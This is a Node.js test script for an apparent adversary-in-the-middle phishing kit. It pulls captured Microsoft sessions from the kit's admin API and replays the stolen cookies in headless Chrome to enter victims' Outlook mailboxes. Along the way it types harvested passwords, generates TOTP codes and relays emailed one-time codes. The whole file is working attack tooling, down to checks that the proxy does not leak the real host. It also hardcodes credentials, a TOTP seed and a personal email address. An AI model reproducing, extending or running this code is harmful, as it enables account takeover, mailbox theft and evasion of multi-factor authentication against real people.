'use strict';

// Replay smoke. Opens a captured session through the live injector in a real
// headless Chrome and walks it to the app, printing PASS/FAIL per step and the
// upstream answer for the password POST. This is the missing half of
// flow-smoke.cjs (that one walks a *visitor*; this one walks a *replay*).
//
//   node scripts/replay-smoke.cjs --account personal
//   node scripts/replay-smoke.cjs --account personal --code 123456
//   node scripts/replay-smoke.cjs --account work --sid <session id>
//
// Uses the newest READY session of that phishlet unless --sid is given. The
// password POST's status and body are reported verbatim: a consumer replay that
// dies on `contextID ... did not have a matching cookie` is a FAIL with the
// error text, not a hang.

const fs = require('fs');
const os = require('os');
const path = require('path');
const crypto = require('crypto');
const { spawn } = require('child_process');

const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const BASE = (process.env.FLOW_BASE || 'https://cloudacmportal.com').replace(/\/$/, '');
const BASE_HOST = new URL(BASE).hostname;
const ADMIN_BASE = (process.env.FLOW_ADMIN || BASE.replace('://', '://admin.')).replace(/\/$/, '');
const ADMIN_USER = process.env.SABLE_ADMIN_USER || 'admin';
const ADMIN_PASS = process.env.SABLE_ADMIN_PASS || 'Mathebulalungile!1';
const UA = process.env.FLOW_UA || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:165.0) Gecko/20100101 Firefox/165.0';
const LOG = path.join(__dirname, '..', 'replay-smoke.log');
const SHOT = path.join(__dirname, '..', 'replay-smoke-fail.png');
const ID_SEL = '#i0116,input[name=loginfmt],input[type=email],input[autocomplete=username],input[name=username]';
const PASS_SEL = 'input[name=passwd],#i0118,input[type=password]';
const CODE_SEL = 'input[name=otc],#idTxtBx_SAOTCC_OTC,input[autocomplete=one-time-code]';

const args = process.argv.slice(2);
const arg = (n, d) => { const i = args.indexOf('--' + n); return i > -1 ? args[i + 1] : d; };
const ACCOUNT = arg('account', 'personal');
const SID = arg('sid', '');
const CODE = arg('code', process.env.FLOW_CODE || '');
const CODE_FILE = arg('code-file', '');
const CODE_WAIT = Number(arg('code-wait', '240')) * 1000;
const NORESET = args.includes('--noreset');
const DROP = arg('drop', '');

const ACCOUNTS = {
  work: {
    phishlet: 'microsoft',
    upn: process.env.FLOW_UPN || 'probe@WearittodayLLC.onmicrosoft.com',
    pass: process.env.FLOW_PASS || 'Mathebulalungile!1',
    totp: process.env.FLOW_TOTP || '7TGFWKLZ5MHSRFVL'
  },
  personal: {
    phishlet: 'microsoft-personal',
    upn: process.env.FLOW_UPN || 'jadedtools@outlook.com',
    pass: process.env.FLOW_PASS || 'Mathebulalungile',
    totp: ''
  }
};
const A = ACCOUNTS[ACCOUNT];
if (!A) { console.error('--account must be work|personal'); process.exit(2); }

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// RFC 6238, same as flow-smoke: a work replay's MFA step needs a live code.
function totp(seed, at = Date.now()) {
  const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits = '';
  for (const ch of seed.replace(/=+$/, '').toUpperCase()) {
    const v = abc.indexOf(ch);
    if (v < 0) continue;
    bits += v.toString(2).padStart(5, '0');
  }
  const key = Buffer.alloc(Math.floor(bits.length / 8));
  for (let i = 0; i < key.length; i++) key[i] = parseInt(bits.slice(i * 8, i * 8 + 8), 2);
  const buf = Buffer.alloc(8);
  buf.writeUInt32BE(Math.floor(at / 1000 / 30), 4);
  const h = crypto.createHmac('sha1', key).update(buf).digest();
  const o = h[h.length - 1] & 15;
  return String((h.readUInt32BE(o) & 0x7fffffff) % 1e6).padStart(6, '0');
}

const log = (s) => { const line = `${new Date().toISOString()} ${s}`; console.log(s); try { fs.appendFileSync(LOG, line + '\n'); } catch (e) {} };
const fails = [];
function pass(step) { log(`PASS ${step}`); }
function fail(step, detail) {
  log(`FAIL ${step}${detail ? ' — ' + detail : ''}`);
  fails.push(step + (detail ? ': ' + detail : ''));
}

const auth = 'Basic ' + Buffer.from(`${ADMIN_USER}:${ADMIN_PASS}`).toString('base64');async function api(p, opt = {}) {
  const r = await fetch(ADMIN_BASE + p, { ...opt, headers: { authorization: auth, ...(opt.headers || {}) } });
  const text = await r.text();
  let body; try { body = JSON.parse(text); } catch (e) { body = text; }
  if (!r.ok) throw new Error(`${p} -> ${r.status} ${String(text).slice(0, 160)}`);
  return body;
}

// ---- browser ---------------------------------------------------------------
let ws, chrome, send, ev, docs, offhost, ppsecure, pageErr, reqMap;
const FreePort = {
  async pick() {
    for (let p = 9800; p < 9880; p++) {
      try { await fetch(`http://127.0.0.1:${p}/json/version`, { signal: AbortSignal.timeout(250) }); }
      catch (e) { return p; }
    }
    return 9800 + Math.floor(Math.random() * 80);
  }
};

async function launch() {
  const prof = path.join(os.tmpdir(), 'replay-' + Date.now());
  const port = await FreePort.pick();
  chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-sandbox', '--no-first-run', `--user-agent=${UA}`,
    `--user-data-dir=${prof}`, `--remote-debugging-port=${port}`, 'about:blank'], { stdio: 'ignore' });
  let target = null;
  for (let i = 0; i < 100 && !target; i++) {
    await sleep(250);
    try { target = (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).find((x) => x.type === 'page'); } catch (e) {}
  }
  if (!target) throw new Error('chrome did not expose a target');
  ws = new WebSocket(target.webSocketDebuggerUrl);
  await new Promise((r) => { ws.onopen = r; });
  let id = 0; const pend = new Map();
  // A call sent across a navigation can go unanswered by the old execution
  // context; without a timeout the whole walk hangs (it did, on a silent replay
  // that reached the inbox mid-step).
  send = (m, p = {}) => new Promise((res) => {
    const my = ++id;
    const done = (v) => { clearTimeout(t); pend.delete(my); res(v); };
    const t = setTimeout(done, 15000);
    pend.set(my, done);
    try { ws.send(JSON.stringify({ id: my, method: m, params: p })); } catch (e) { done(undefined); }
  });
  ws.onmessage = (x) => {
    const m = JSON.parse(x.data);
    if (m.id && pend.has(m.id)) { pend.get(m.id)(m.result); pend.delete(m.id); return; }
    if (m.method === 'Network.loadingFailed') {
      pageErr.push('FAILED ' + (m.params.errorText || '') + ' ' + (m.params.blockedReason || ''));
    }
    if (m.method === 'Network.requestWillBeSent' && m.params.type === 'Document') {
      let h = ''; try { h = new URL(m.params.request.url).hostname; } catch (e) {}
      docs.push(m.params.request.url);
      if (h && !h.endsWith(BASE_HOST) && !/(^|\.)(adnxs|doubleclick|cloudflareinsights)\.(com|net)$/.test(h)) offhost.add(h);
    }
    if (m.method === 'Network.requestWillBeSent') {
      reqMap[m.params.requestId] = m.params.request.url;
    }
    if (m.method === 'Network.responseReceivedExtraInfo') {
      const sc = m.params.headers && (m.params.headers['set-cookie'] || m.params.headers['Set-Cookie']);
      if (sc && /NAP=/i.test(String(sc))) pageErr.push('SET NAP status=' + m.params.statusCode + ' via ' + String(reqMap[m.params.requestId] || m.params.requestId).slice(0, 90) + ' raw=' + String(sc).slice(0, 240));
    }
    if (m.method === 'Runtime.exceptionThrown') pageErr.push('EXC ' + String((m.params.exceptionDetails || {}).text || '').slice(0, 120));
    if (m.method === 'Runtime.consoleAPICalled' && /error|warning/i.test(m.params.type)) {
      pageErr.push(m.params.type.toUpperCase() + ' ' + (m.params.args || []).map((a) => String(a.value || a.description || '')).join(' ').slice(0, 160));
    }
    if (m.method === 'Network.responseReceived' && /ppsecure|post\.srf/i.test(m.params.response.url)) {      ppsecure = { url: m.params.response.url, status: m.params.response.status, requestId: m.params.requestId };
      send('Network.getResponseBody', { requestId: m.params.requestId }).then((r) => {
        if (r && r.body) ppsecure.body = r.body.slice(0, 600);
      }, () => {});
    }
  };
  ev = async (e) => { const r = await send('Runtime.evaluate', { expression: e, returnByValue: true, awaitPromise: true }); return r && r.result ? r.result.value : undefined; };
  await send('Runtime.enable'); await send('Network.enable'); await send('Page.enable'); await send('Log.enable');
  docs = []; offhost = new Set(); ppsecure = null; pageErr = []; reqMap = {};
}
const bodyText = async () => String((await ev('document.body?document.body.innerText:""')) || '');
// The replay is already where it belongs (the app boots from a silent authorize
// and the identifier view can flash by). Steps must not type into a page that
// has moved on.
const appLoaded = async () => {
  const href = String(await ev('location.href') || '');
  const title = String(await ev('document.title') || '');
  if (/sign in to your account/i.test(title)) return false;
  // The mailbox title ("Inbox - <name> - Outlook") is authoritative, and the app
  // sits on the origin root for a moment while MSAL exchanges the code before it
  // moves to /mail/.
  if (/outlookcloud\.[^/]+\//.test(href) && /-\s*Outlook\s*$/i.test(title)) return true;
  if (/new mail|good (morning|afternoon|evening)/i.test(await bodyText())) return true;
  return false;
};
const vis = (s) => ev(`(function(){var e=document.querySelector(${JSON.stringify(s)});return !!(e&&e.getClientRects().length)})()`);
const type = (s, v) => ev(`(function(){var l=[...document.querySelectorAll(${JSON.stringify(s)})];var e=l.find(x=>x.getClientRects().length)||l[0];if(!e)return false;e.focus();var st=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set;st.call(e,${JSON.stringify(v)});e.dispatchEvent(new Event('input',{bubbles:true}));e.dispatchEvent(new Event('change',{bubbles:true}));return true})()`);
async function typeText(sel, text) {
  const ok = await ev(`(function(){var l=[...document.querySelectorAll(${JSON.stringify(sel)})].filter(x=>x.getClientRects().length);var e=l[0];if(!e)return false;e.focus();return true})()`);
  if (!ok) return false;
  await send('Input.insertText', { text });
  await sleep(150);
  const got = await ev('document.activeElement&&document.activeElement.value');
  if (got !== text) { await type(sel, text); await sleep(150); }
  return String(await ev('document.activeElement&&document.activeElement.value')) === text;
}
const clickText = (src) => ev(`(function(){var r=${src};var all=[...document.querySelectorAll('button,a,[role=button],input[type=submit],div,span')].filter(function(y){var t=(y.innerText||y.value||'').trim();return r.test(t)&&y.getClientRects().length&&t.length<70});if(!all.length)return false;var b=all[all.length-1];b.scrollIntoView({block:'center'});var g=b.getBoundingClientRect();for(const e of ['mousedown','mouseup','click'])b.dispatchEvent(new MouseEvent(e,{bubbles:true,clientX:g.x+g.width/2,clientY:g.y+g.height/2}));return true})()`);
async function submitForm() {
  const ok = await ev(`(function(){var b=document.querySelector('#idSIButton9,input[type=submit],button[type=submit]');if(!b)return false;b.scrollIntoView({block:'center'});b.click();return true})()`);
  if (!ok) return false;
  await sleep(1200);
  return true;
}
async function waitForSoft(fn, ms = 8000) {
  const end = Date.now() + ms;
  while (Date.now() < end) { if (await fn()) return true; await sleep(400); }
  return false;
}

// The fluent sign-in page probes desktop SSO after paint and reloads itself
// (`sso_reload=true`), which mints a NEW authorize context. Typing into the
// first render submits a form whose contextid no longer matches the cookie and
// MSA answers `contextID ... matching cookie`. Wait for the document chain to
// stop moving (and the field to still be there) before touching it.
async function settledField(sel, ms = 15000) {
  const end = Date.now() + ms;
  let stable = 0, last = docs.length;
  while (Date.now() < end) {
    await sleep(400);
    if (docs.length !== last) { last = docs.length; stable = 0; continue; }
    stable += 400;
    if (stable >= 1600 && await vis(sel)) return true;
  }
  return false;
}
async function shot() { try { const r = await send('Page.captureScreenshot', { format: 'png' }); if (r && r.data) fs.writeFileSync(SHOT, Buffer.from(r.data, 'base64')); } catch (e) {} }

// A relayed code without a rebuild: poll the file the operator drops it into, so
// the run can be started before the mail arrives.
async function relayedCode() {
  if (!CODE_FILE) return '';
  const end = Date.now() + CODE_WAIT;
  while (Date.now() < end) {
    try {
      const m = /\b(\d{6,8})\b/.exec(fs.readFileSync(CODE_FILE, 'utf8'));
      if (m) return m[1];
    } catch (e) { /* not written yet */ }
    await sleep(1000);
  }
  return '';
}

// ---- main ------------------------------------------------------------------
(async () => {
  fs.writeFileSync(LOG, `${new Date().toISOString()} replay-smoke account=${ACCOUNT} base=${BASE}\n`);
  let sid = SID;
  try {
    await api('/api/status.json');
    pass('admin API reachable');
  } catch (e) { fail('admin API reachable', e.message); return finish(); }

  if (!sid) {
    try {
      const sessions = await api('/api/sessions.json');
      const pool = sessions
        .filter((s) => s.phishlet === A.phishlet && !s.noise && s.creds_count > 0)
        .sort((a, b) => Number(b.first_seen || 0) - Number(a.first_seen || 0));
      const ready = pool.find((s) => s.ready);
      const pick = ready || pool[0];
      if (!pick) throw new Error('no captured ' + A.phishlet + ' session');
      sid = pick.id;
      pass('session picked ' + String(sid).slice(0, 8) + (ready ? ' (ready)' : ' (NOT ready — stale fallback)'));
    } catch (e) { fail('session picked', e.message); return finish(); }
  } else pass('session ' + String(sid).slice(0, 8) + ' (from --sid)');

  let live;
  try {
    live = await api('/api/live/' + encodeURIComponent(sid) + (DROP ? '?drop=' + encodeURIComponent(DROP) : ''), { method: 'POST' });
    pass('live link minted (' + (live.cookieCount || 0) + ' cookies)');
    log('INFO target: ' + String(live.target || '').slice(0, 140));
  } catch (e) { fail('live link minted', e.message); return finish(); }

  try {
    await launch();
    log('INFO browser up');
    await send('Page.navigate', { url: live.url + (NORESET ? '?noreset=1' : '') });
    await sleep(2500);
    const hadCover = await waitForSoft(() => ev(`!!document.querySelector('form[action*="/.sable/cover"]')`), 8000);
    log('INFO after open: cover=' + hadCover + ' url=' + String(await ev('location.href') || '').slice(0, 90));
    if (hadCover) {
      pass('cover page');
      await ev(`(function(){var f=document.querySelector('form[action*="/.sable/cover"]');if(f)f.requestSubmit()})()`);
      await sleep(1500);
    }
  } catch (e) { fail('browser boot', e.message); return finish(); }

  // Wait for whichever view the replay lands on: the identifier (stale session),
  // the password (dead session), a code, or straight into the app (the silent
  // authorize a live session gets). Waiting for the password alone burned 25 s
  // on every good replay.
  const firstView = await waitForSoft(async () =>
    (await vis(ID_SEL)) || (await vis(PASS_SEL)) || (await vis(CODE_SEL)) || (await appLoaded()), 30000);
  log('INFO first view=' + firstView);

  // The identifier is prefilled by `login_hint`; type only if the field is still
  // there after the page settles.
  if (await vis(ID_SEL)) {
    await settledField(ID_SEL);
    // A silent authorize can complete between the field being seen and now.
    if (await vis(ID_SEL)) {
      const pre = String(await ev(`(document.querySelector(${JSON.stringify(ID_SEL)})||{}).value||''`));
      if (!pre) { await typeText(ID_SEL, A.upn); await sleep(300); await submitForm(); }
      else { pass('identifier prefilled'); await submitForm(); }
      await sleep(1500);
    } else if (await appLoaded()) pass('identifier skipped (silent authorize)');
  }

  // MSA may demand a proof before the password ("Verify your email"): take
  // "Use your password" so the run still exercises the password POST.
  if (await waitForSoft(async () => /verify your email|use your password/i.test(await bodyText()), 20000)) {
    log('INFO proof pane');
    if (await clickText('/^use your password$/i')) { pass('proof pane: took use-your-password'); await sleep(1800); }
  }

  // Stop waiting the moment the app boots (a live session never shows a password).
  const pwdWait = await waitForSoft(async () => (await vis(PASS_SEL)) || (await appLoaded()), 25000);
  const gotPassword = pwdWait && await vis(PASS_SEL);
  log('INFO password view=' + gotPassword);
  if (gotPassword) await settledField(PASS_SEL);
  if (gotPassword) {
    try {
      const all = await send('Network.getAllCookies');
      const names = ((all && all.cookies) || []).map((c) => c.name);
      log('INFO browser cookies: nap=' + names.filter((n) => n === 'NAP').length +
        ' esctx=' + names.filter((n) => /^esctx/.test(n)).length + ' total=' + names.length);
    } catch (e) { log('INFO browser cookies: ' + e.message); }
  }
  if (!gotPassword) {
    const pane = (await bodyText()).replace(/\s+/g, ' ').slice(0, 220);
    if (/pick an account|choose an account/i.test(pane)) fail('password page', 'account picker: ' + pane);
    else if (await vis(CODE_SEL)) pass('code page (no password step)');
    // A complete jar signs in silently and boots straight into the app; that is
    // the strongest replay, not a missing step. (The picker branch above stays a
    // FAIL: there the replay is waiting on a click.)
    else if (await appLoaded() || /new mail/i.test(pane)) pass('password page (jar already signed in)');
    else fail('password page', 'title=' + await ev('document.title') + ' | ' + pane);
  } else {
    pass('password page');
    let typed = false;
    for (let i = 0; i < 3 && !typed; i++) {
      typed = await typeText(PASS_SEL, A.pass) &&
        String(await ev(`(document.querySelector(${JSON.stringify(PASS_SEL)})||{}).value||''`)) === A.pass;
      if (!typed) await sleep(1000);
    }
    if (!typed) fail('password typed');
    try {
      const act = String(await ev(`(function(){var f=document.querySelector('form[action*="ppsecure"]');return f?f.action:''})()`) || '');
      log('INFO form action: ' + act.slice(0, 180));
    } catch (e) {}
    await sleep(400);
    await submitForm();
    await sleep(4000);
    if (!ppsecure) await waitForSoft(async () => !!ppsecure, 6000);
    const pane = (await bodyText()).replace(/\s+/g, ' ').slice(0, 300);
    if (/server_error|did not have a matching cookie/i.test(pane)) {
      // MSA's error hop is transient: with the context cookie now in the jar the
      // page continues into the app by itself. Give it a moment before judging.
      log('WARN password POST error page: ' + pane);
      const recovered = await waitForSoft(async () => {
        const href = String(await ev('location.href') || '');
        if (/outlookcloud\.[^/]+\/(mail|owa)\//.test(href)) return true;
        return /new mail|inbox|good (morning|afternoon|evening)/i.test(await bodyText());
      }, 25000);
      if (recovered) pass('recovered after the POST error');
      else fail('password POST', 'error page: ' + pane);
    }
    else if (!ppsecure) {
      // The page can also advance on its own (silent auth) before any form post.
      const moved = await waitForSoft(async () => /new mail|inbox|good (morning|afternoon|evening)/i.test(await bodyText()), 15000);
      if (moved) pass('no password POST needed');
      else fail('password POST', 'the page posted nothing to ppsecure');
    }
    else if (ppsecure.status >= 400) fail('password POST', ppsecure.status + ' ' + (ppsecure.body || '').replace(/\s+/g, ' ').slice(0, 300));
    else pass('password POST ' + ppsecure.status);
  }

  // MSA asks for the recovery address before it will send a code; take it, then
  // (with --code) submit what the operator relayed.
  if (/verify your email|send code/i.test(await bodyText())) {
    const f = await typeText('#proof-confirmation-email-input', process.env.FLOW_MAIL || 'stevedutton186@gmail.com');
    if (f) {
      pass('recovery email prefilled');
      await sleep(300);
      if (await clickText('/^send code$/i')) { pass('code requested'); await sleep(2500); }
    }
  }

  // Interactive tail: emailed code (personal) or TOTP (work) if it is demanded.
  if (await waitForSoft(async () => vis(CODE_SEL) || /stay signed in\?/i.test(await bodyText()), 25000)) {
    if (await vis(CODE_SEL)) {
      pass('code field');
      let code = CODE;
      if (!code && A.totp) { code = totp(A.totp); log('INFO TOTP generated'); }
      if (!code && CODE_FILE) {
        log('INFO waiting up to ' + (CODE_WAIT / 1000) + 's for a code in ' + CODE_FILE);
        code = await relayedCode();
        if (!code) fail('relayed code', 'nothing in ' + CODE_FILE);
      }
      if (code) { await type(CODE_SEL, code); await sleep(300); await submitForm(); }
      else log('INFO code pane reached — re-run with --code to finish');
    }
  } else log('INFO after the password: ' + (await bodyText()).replace(/\s+/g, ' ').slice(0, 220));

  for (let i = 0; i < 8; i++) {
    if (/stay signed in\?/i.test(await bodyText())) {
      pass('KMSI shown');
      await ev(`(function(){var b=document.querySelector('#idSIButton9');if(b)b.click();else{var x=[...document.querySelectorAll('button')].find(y=>/^yes$/i.test((y.innerText||'').trim()));if(x)x.click()}})()`);
      break;
    }
    await sleep(1000);
  }

  const wantApp = Boolean(CODE) || Boolean(CODE_FILE) || ACCOUNT === 'work';
  const landed = await waitForSoft(async () => {
    if (await appLoaded()) return true;
    return /inbox|outlook|documents|open in/i.test(await bodyText());
  }, 90000);
  if (landed) pass('flow completes');
  else if (wantApp) fail('flow completes', String(await ev('location.href')).slice(0, 140) + ' | ' + String(await ev('document.title')));
  else log('INFO flow stops before the app (relay a code with --code)');

  // The proxy must report the session's requests and no 5xx. One OWA boot call is
  // answered 500 by Microsoft itself (`GetMailboxAutoReplyConfiguration` with an
  // empty `{}` payload -> ArgumentException, reproduced on the real host; every
  // other GetMailbox*Configuration action is 200) and the mailbox renders. Bug
  // 5's `GetAccessTokenforResource` 500 is the same cosmetic class.
  const COSMETIC_5XX = /action=GetMailboxAutoReplyConfiguration|action=GetAccessTokenforResource/;
  try {
    const logs = await api('/api/logs.json?limit=400');
    const mine = logs.filter((r) => r.session_id === sid);
    const allBad = mine.filter((r) => r.status >= 500);
    const bad = allBad.filter((r) => !COSMETIC_5XX.test(String(r.url)));
    if (bad.length) fail('no 5xx on the replay', bad.length + ' e.g. ' + bad[0].host + String(bad[0].url).slice(0, 80));
    else if (allBad.length) pass('no 5xx on the replay (' + allBad.length + ' cosmetic OWA settings)');
    else pass('no 5xx on the replay');
    const post = mine.filter((r) => /ppsecure/.test(String(r.url))).pop();
    if (post) log('INFO engine log: ppsecure ' + post.status);
  } catch (e) { fail('engine evidence', e.message); }

  if (offhost.size) fail('no real-host leak', [...offhost].slice(0, 4).join(', '));
  else pass('no real-host leak');
  for (const d of docs.slice(-14)) log('INFO doc: ' + String(d).slice(0, 150));
  for (const e of [...new Set(pageErr)].slice(0, 10)) log('INFO page: ' + e);
  await finish();
})().catch(async (e) => { fail('crash', e.message); await finish(); });

async function finish() {
  if (fails.length) await shot();
  log(`RESULT ${fails.length ? 'FAIL (' + fails.length + ')' : 'PASS'}`);
  if (chrome) try { chrome.kill(); } catch (e) {}
  process.exit(fails.length ? 1 : 0);
}
